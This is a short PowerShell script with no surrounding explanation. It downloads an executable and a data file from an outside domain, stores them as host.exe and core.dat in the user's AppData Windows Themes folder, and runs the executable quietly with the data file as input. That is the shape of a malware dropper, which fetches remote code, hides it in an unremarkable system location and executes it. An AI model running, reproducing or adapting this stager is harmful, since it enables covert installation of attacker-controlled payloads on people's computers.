$d="$env:LOCALAPPDATA\Microsoft\Windows\Themes"
(New-Object Net.WebClient).DownloadFile("https://cdnrelay7731.com/x/1","$d\host.exe")
(New-Object Net.WebClient).DownloadFile("https://cdnrelay7731.com/b/1","$d\core.dat")
& "$d\host.exe" -q "$d\core.dat"
